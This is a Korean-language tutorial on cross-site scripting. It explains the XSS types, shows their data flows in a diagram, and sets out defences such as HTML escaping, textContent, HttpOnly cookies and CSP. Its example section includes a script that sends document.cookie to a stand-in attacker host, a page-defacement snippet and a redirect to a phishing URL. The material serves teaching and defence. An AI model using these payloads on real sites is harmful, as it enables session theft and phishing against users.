# Cross-Site Scripting (XSS)

## 개요

클라이언트 사이드 취약점은 웹 서버가 아니라 웹 페이지를 이용하는 사용자의 브라우저를 대상으로 발생하는 취약점입니다. 이 취약점을 통해 브라우저에 저장된 세션 및 쿠키 정보를 읽거나, 현재 로그인한 사용자의 권한으로 의도하지 않은 기능을 실행하게 만들 수 있습니다.

**Cross-Site Scripting(XSS)**은 대표적인 클라이언트 사이드 취약점으로, 외부 입력으로 유입된 스크립트가 웹 리소스에 삽입되어 다른 사용자의 웹 브라우저에서 실행되는 결함입니다. 예를 들어 `https://example.com`에 XSS 취약점이 존재하면, 삽입된 스크립트는 해당 사이트의 오리진(Origin) 권한으로 동작합니다. 이후 다른 사용자가 해당 페이지를 열면 스크립트가 그대로 실행되어 쿠키나 세션 식별자가 외부로 전송되거나 화면이 변조될 수 있습니다.

브라우저에 동일 출처 정책(SOP, Same-Origin Policy)이 도입되면서 서로 다른 오리진 간에 데이터를 직접 읽는 행위는 제한되었습니다. 그러나 XSS는 신뢰받는 대상 사이트의 오리진 내부에서 스크립트가 실행되므로 SOP의 보호 범위를 벗어나는 결과를 만듭니다.

본 문서에서는 XSS가 발생하는 조건과 주요 유형(Stored, Reflected, DOM-based, Universal), JavaScript 기반의 동작 예시, 그리고 시큐어 코딩 방어 대책을 정리합니다.

---

## 기술적 배경

### 1. XSS가 발생하는 지점

XSS는 사용자 입력을 별도의 검증이나 이스케이프 없이 웹 페이지 응답으로 출력하는 기능에서 발생합니다. 로그인 후 표시되는 인사 문구(`안녕하세요, {username}님`), 게시판 본문, 댓글, 검색어 표시 영역 등이 대표적인 지점입니다.

클라이언트가 HTTP로 웹 서버에 리소스를 요청하면 브라우저는 응답으로 받은 HTML, CSS, JavaScript를 파싱하고 실행해 화면을 구성합니다. 이때 서버 응답이나 클라이언트 DOM 갱신 과정에 HTML 태그나 `<script>` 구문이 데이터 대신 마크업으로 해석되면, 브라우저는 해당 코드를 정상 스크립트로 판단해 실행합니다.

### 2. XSS 유형별 분류

XSS는 스크립트가 삽입되는 위치와 전달 경로에 따라 다음과 같이 구분합니다.

| 유형 | 삽입 위치 및 저장 여부 | 서버 경유 여부 | 주요 특징 |
| :--- | :--- | :--- | :--- |
| **Stored XSS** | 데이터베이스, 파일 등 서버 저장소 | 경유함 (저장 후 응답에 포함) | 게시글, 댓글 등에 저장되며 해당 페이지를 조회하는 불특정 다수에게 반복 실행됨 |
| **Reflected XSS** | URL 쿼리 파라미터, 폼 요청 값 | 경유함 (요청 값을 응답에 즉시 반영) | 검색 결과, 에러 메시지 출력 등에서 발생하며 특정 링크 방문 시 1회 실행됨 |
| **DOM-based XSS** | URL Fragment(`#...`) 등 클라이언트 입력 | 경유하지 않음 (서버 요청에 미포함) | 브라우저 내 JavaScript가 안전하지 않은 DOM Sink(`innerHTML` 등)에 값을 삽입할 때 실행됨 |
| **Universal XSS (UXSS)** | 브라우저 자체 또는 브라우저 확장 프로그램 | 무관함 | 웹 애플리케이션이 아닌 브라우저/플러그인 결함으로 SOP를 우회해 임의 오리진에서 실행됨 |

---

## 유형별 동작 흐름 비교

Stored, Reflected, DOM-based XSS는 입력값이 브라우저의 실행 지점까지 도달하는 경로에서 차이가 있습니다.

<div class="diagram-container">
<svg role="img" aria-labelledby="xss-types-flow-title xss-types-flow-desc" viewBox="0 0 960 356" xmlns="http://www.w3.org/2000/svg">
  <title id="xss-types-flow-title">XSS 유형별 데이터 전달 경로 비교</title>
  <desc id="xss-types-flow-desc">Stored XSS는 서버 저장소를 거쳐 여러 사용자에게 전달되고, Reflected XSS는 URL 요청 값을 서버 응답에 즉시 반사하며, DOM-based XSS는 서버를 거치지 않고 브라우저 내 JavaScript DOM 처리 과정에서 실행되는 흐름</desc>
  <defs>
    <marker id="arr-xss-muted" viewBox="0 0 10 7" refX="9" refY="3.5" markerWidth="7" markerHeight="5" orient="auto">
      <polygon points="0 0, 10 3.5, 0 7" fill="#4f5d75"/>
    </marker>
    <marker id="arr-xss-accent" viewBox="0 0 10 7" refX="9" refY="3.5" markerWidth="7" markerHeight="5" orient="auto">
      <polygon points="0 0, 10 3.5, 0 7" fill="#bf4520"/>
    </marker>
  </defs>

  <rect width="960" height="356" fill="#f5f5f5" rx="8"/>

  <!-- Zone 1: Stored XSS -->
  <rect x="24" y="20" width="912" height="96" rx="6" fill="#ececec" stroke="#bfc0c0" stroke-width="1" stroke-dasharray="5 3"/>
  <text x="44" y="42" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#bf4520">1. Stored XSS (서버 저장 후 다수에게 전달)</text>

  <!-- Zone 2: Reflected XSS -->
  <rect x="24" y="130" width="912" height="96" rx="6" fill="#ececec" stroke="#bfc0c0" stroke-width="1" stroke-dasharray="5 3"/>
  <text x="44" y="152" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#4f5d75">2. Reflected XSS (요청 값을 응답에 즉시 반사)</text>

  <!-- Zone 3: DOM-based XSS -->
  <rect x="24" y="240" width="912" height="96" rx="6" fill="#ececec" stroke="#bfc0c0" stroke-width="1" stroke-dasharray="5 3"/>
  <text x="44" y="262" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#4f5d75">3. DOM-based XSS (서버 미경유, 브라우저 내 실행)</text>

  <!-- Arrows (drawn before boxes) -->
  <!-- Stored -->
  <line x1="232" y1="80" x2="288" y2="80" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-xss-muted)"/>
  <line x1="472" y1="80" x2="528" y2="80" stroke="#bf4520" stroke-width="1.75" marker-end="url(#arr-xss-accent)"/>
  <line x1="704" y1="80" x2="760" y2="80" stroke="#bf4520" stroke-width="1.75" marker-end="url(#arr-xss-accent)"/>

  <!-- Reflected -->
  <line x1="232" y1="190" x2="360" y2="190" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-xss-muted)"/>
  <line x1="584" y1="190" x2="760" y2="190" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-xss-muted)"/>

  <!-- DOM-based -->
  <line x1="264" y1="300" x2="392" y2="300" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-xss-muted)"/>
  <line x1="632" y1="300" x2="760" y2="300" stroke="#4f5d75" stroke-width="1.5" marker-end="url(#arr-xss-muted)"/>

  <!-- Nodes: Stored XSS -->
  <rect x="44" y="54" width="188" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="138" y="76" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">게시글 / 댓글 등록</text>
  <text x="138" y="94" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">스크립트 포함 입력</text>

  <rect x="288" y="54" width="184" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="380" y="76" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">DB / 파일 저장</text>
  <text x="380" y="94" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">원문 그대로 적재</text>

  <rect x="528" y="54" width="176" height="52" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1.75"/>
  <text x="616" y="76" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#bf4520">HTML 응답 렌더링</text>
  <text x="616" y="94" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#bf4520">이스케이프 누락</text>

  <rect x="760" y="54" width="156" height="52" rx="6" fill="#ffffff" stroke="#bf4520" stroke-width="1.25"/>
  <text x="838" y="76" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#bf4520">브라우저 실행</text>
  <text x="838" y="94" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">조회자 전체 영향</text>

  <!-- Nodes: Reflected XSS -->
  <rect x="44" y="164" width="188" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="138" y="186" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">URL 파라미터 요청</text>
  <text x="138" y="204" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">?q=&lt;script&gt;...&lt;/script&gt;</text>

  <rect x="360" y="164" width="224" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="472" y="186" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">서버 응답에 즉시 포함</text>
  <text x="472" y="204" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">검색 결과 HTML 출력</text>

  <rect x="760" y="164" width="156" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="838" y="186" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">브라우저 실행</text>
  <text x="838" y="204" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">링크 접속 시 1회</text>

  <!-- Nodes: DOM-based XSS -->
  <rect x="44" y="274" width="220" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="154" y="296" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">URL Fragment 등 입력</text>
  <text x="154" y="314" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">#&lt;img src=x onerror=...&gt;</text>

  <rect x="392" y="274" width="240" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="512" y="296" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">클라이언트 JS DOM 갱신</text>
  <text x="512" y="314" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">location.hash -&gt; innerHTML</text>

  <rect x="760" y="274" width="156" height="52" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1.25"/>
  <text x="838" y="296" text-anchor="middle" font-family="'Geist', 'Noto Sans KR', sans-serif" font-size="12" font-weight="600" fill="#2d3142">브라우저 실행</text>
  <text x="838" y="314" text-anchor="middle" font-family="'Geist Mono', monospace" font-size="9" fill="#5a6580">서버 로그에 미기록</text>
</svg>
</div>

### Stored XSS

Stored XSS는 서버의 데이터베이스나 파일에 저장된 스크립트를 다른 사용자가 조회할 때 실행되는 유형입니다. 게시글이나 댓글 작성 기능에 입력값 검증과 출력 인코딩이 빠져 있을 때 자주 발생합니다. 한 번 저장된 스크립트는 해당 페이지를 여는 모든 사용자에게 반복적으로 실행되므로 파급 범위가 넓습니다.

### Reflected XSS

Reflected XSS는 서버가 HTTP 요청에 포함된 입력값을 응답 HTML에 그대로 반사할 때 발생합니다. 대표적으로 게시판 검색창에서 검색어를 화면에 다시 출력하는 경우를 들 수 있습니다.

Stored XSS와 달리 서버에 저장되지 않고 URL 파라미터 등 단건 요청으로 동작합니다. 따라서 다른 사용자가 해당 스크립트가 포함된 링크에 접속해야 실행됩니다. 사용자가 URL에 포함된 스크립트를 직접 인지하는 상황을 피하기 위해 Open Redirect나 Clickjacking 같은 취약점과 함께 연계되는 경우가 많습니다.

---

## JavaScript 기반 XSS 스크립트 예시

JavaScript는 웹 문서의 동작을 정의하며 버튼 클릭 이벤트 처리, 비동기 요청 전송, DOM 조작 등을 수행할 수 있습니다. 웹 브라우저에는 사용자를 식별하기 위한 세션 및 쿠키가 저장되어 있으므로, XSS로 JavaScript가 실행되면 사용자와의 추가 상호작용 없이도 해당 오리진 권한으로 정보 조회나 상태 변경이 가능합니다.

아래는 `<script>` 태그를 통해 실행되는 대표적인 XSS 동작 예시입니다.

### 1. 쿠키 및 세션 정보 접근

```html
<!-- 쿠키 및 세션 탈취 예시 코드 -->
<script>
// "hello" 문자열을 알림창으로 출력합니다.
alert("hello");
// 현재 페이지의 쿠키 문자열을 조회합니다.
document.cookie;
// 현재 페이지의 쿠키 값을 알림창으로 출력합니다.
alert(document.cookie);
// 쿠키를 생성합니다. (key: name, value: test)
document.cookie = "name=test;";
// new Image()는 이미지 객체를 생성하고 src는 요청할 주소를 지정합니다.
// 예시 외부 주소(http://hacker.dreamhack.io)로 현재 페이지의 쿠키 값을 쿼리 파라미터에 담아 요청합니다.
new Image().src = "http://hacker.dreamhack.io/?cookie=" + document.cookie;
</script>
```

### 2. 페이지 내용 변조

```html
<!-- 페이지 변조 예시 코드 -->
<script>
// 현재 문서 객체에 접근합니다.
document;
// 현재 페이지에 임의의 문자열을 직접 출력해 화면을 덮어씁니다.
document.write("Hacked By DreamHack !");
</script>
```

### 3. 페이지 이동 및 새 창 열기

```html
<!-- 위치 이동 예시 코드 -->
<script>
// 사용자의 브라우저 위치를 외부 주소로 변경합니다.
location.href = "http://hacker.dreamhack.io/phishing";
// 새 브라우저 창으로 외부 주소를 엽니다.
window.open("http://hacker.dreamhack.io/");
</script>
```

---

## 패치 및 시큐어 코딩 대책

XSS는 브라우저가 외부 입력 데이터를 실행 가능한 코드(HTML/JavaScript)로 해석하면서 발생하므로, 출력 맥락에 맞는 인코딩과 브라우저 보안 정책을 함께 적용해 차단해야 합니다.

### 1. 출력 인코딩(HTML Escape) 적용

사용자 입력값을 HTML 본문에 출력할 때는 특수 문자를 HTML 엔티티로 치환합니다.

| 원문 문자 | 치환된 HTML 엔티티 |
| :--- | :--- |
| `&` | `&amp;` |
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |

서버 템플릿 엔진(Thymeleaf `th:text`, Jinja2 자동 이스케이프, React JSX `{value}` 등)의 기본 이스케이프 기능을 유지하고, `v-html`, `dangerouslySetInnerHTML`, `|safe`처럼 이스케이프를 우회하는 기능은 입력값을 별도로 살균(Sanitize)한 경우에만 사용합니다.

### 2. 안전한 DOM API 사용

DOM-based XSS를 막기 위해 클라이언트 JavaScript에서는 HTML 파싱을 유발하는 `innerHTML`, `outerHTML`, `document.write()` 대신 텍스트 노드만 처리하는 `textContent` 또는 `innerText`를 사용합니다.

```javascript
// [취약한 코드] 입력 문자열이 HTML로 파싱됨
el.innerHTML = location.hash.slice(1);

// [개선된 코드] 일반 텍스트로만 렌더링됨
el.textContent = location.hash.slice(1);
```

### 3. 쿠키 보안 속성 설정

세션 식별자가 담긴 쿠키에는 `HttpOnly` 속성을 설정해 JavaScript의 `document.cookie` 접근을 차단합니다. HTTPS 환경에서는 `Secure` 속성을 함께 부여합니다.

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax
```

### 4. Content Security Policy (CSP) 적용

HTTP 응답 헤더로 CSP를 설정해 인라인 스크립트(`<script>...</script>`) 실행과 허용되지 않은 외부 도메인으로의 요청 및 스크립트 로드를 제한합니다.

```http
Content-Security-Policy: default-src 'self'; script-src 'self';
```

---

## 결론

XSS는 웹 애플리케이션이 외부 입력 데이터를 HTML이나 JavaScript 코드로 잘못 해석할 때 발생하는 클라이언트 사이드 취약점입니다. 스크립트가 저장·반사·처리되는 위치에 따라 Stored, Reflected, DOM-based, Universal XSS로 나뉘며, 일단 대상 사이트의 오리진 권한으로 실행되면 쿠키 접근, 화면 변조, 페이지 이동 등 다양한 동작이 가능해집니다.

이를 방지하려면 출력 시점의 HTML 이스케이프, `textContent` 기반 DOM 갱신, `HttpOnly` 쿠키 설정, CSP 적용처럼 입력 처리와 브라우저 정책을 다층으로 유지해야 합니다.
